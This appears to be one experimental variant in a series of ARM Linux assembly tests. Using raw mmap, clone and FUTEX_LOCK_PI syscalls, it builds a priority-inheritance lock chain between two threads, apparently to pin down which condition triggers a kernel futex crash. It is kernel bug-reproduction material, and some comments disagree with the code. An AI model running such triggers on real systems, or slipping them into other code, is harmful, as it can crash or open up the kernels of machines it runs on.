.arm
.syntax unified
.global _start
@ b7: b5 with W SLEEPING (nanosleep loop) instead of busy-loop, like sabrina waiter.
@     O owns target, blocks in LOCK_PI(chain). Main returns 0x99.
@   If SURVIVES: W's WAIT_REQUEUE_PI is essential to g8's death.
@   If DIES: PI chain (O blocked on W's lock) + return is fatal.
@ data: 04 target 08 chain 0c mmap 10 pidW 14 pidO 18 marker 1c Wlock 24 Olockt 20 Wflag40? use 40/44
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #0
1:  str r3, [r11, r2]
    add r2, r2, #4
    cmp r2, #0x400
    bne 1b
    str r11, [r11, #0x0c]
    mov r0, #0
    movw r1, #0x0000
    movt r1, #0x0006
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r10, r0
    movw r0, #0x0f00
    movt r0, #0x003d
    movw r1, #0x0000
    movt r1, #0x0001
    add r1, r1, r10
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq dispatch
    str r0, [r11, #0x10]
    movw r0, #0x0f00
    movt r0, #0x003d
    movw r1, #0x0000
    movt r1, #0x0003
    add r1, r1, r10
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq dispatch
    str r0, [r11, #0x14]
    b main_go
dispatch:
    mov r2, sp
    movw r3, #0x0000
    movt r3, #0x0002
    add r3, r3, r10
    cmp r2, r3
    blo role_W
    b role_O
role_W:
    add r0, r11, #0x08
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x1c]
    mov r2, #1
    str r2, [r11, #0x40]
w_loop:
    ldr r4, [r11, #0x114]
    add r4, r4, #1
    str r4, [r11, #0x114]
    mov r3, #0
    str r3, [r11, #0x70]
    movw r3, #0xB280
    movt r3, #0x0EE6
    str r3, [r11, #0x74]
    add r0, r11, #0x70
    mov r1, #0
    mov r7, #162
    svc #0
    b w_loop
role_O:
    add r0, r11, #0x04
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x24]
o_wait_w:
    ldr r3, [r11, #0x40]
    cmp r3, #1
    bne o_wait_w
    add r0, r11, #0x08
    mov r1, #6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x2c]
o_loop:
    ldr r5, [r11, #0x124]
    add r5, r5, #1
    str r5, [r11, #0x124]
    b o_loop
main_go:
mw: ldr r3, [r11, #0x40]
    cmp r3, #1
    bne mw
    mov r3, #0
    str r3, [r11, #0x68]
    movw r3, #0xB280
    movt r3, #0x0EE6
    str r3, [r11, #0x6c]
    add r0, r11, #0x68
    mov r1, #0
    mov r7, #162
    svc #0
    mov r3, #0x99
    str r3, [r11, #0x18]
    mov r0, r11
    pop {r4-r11, lr}
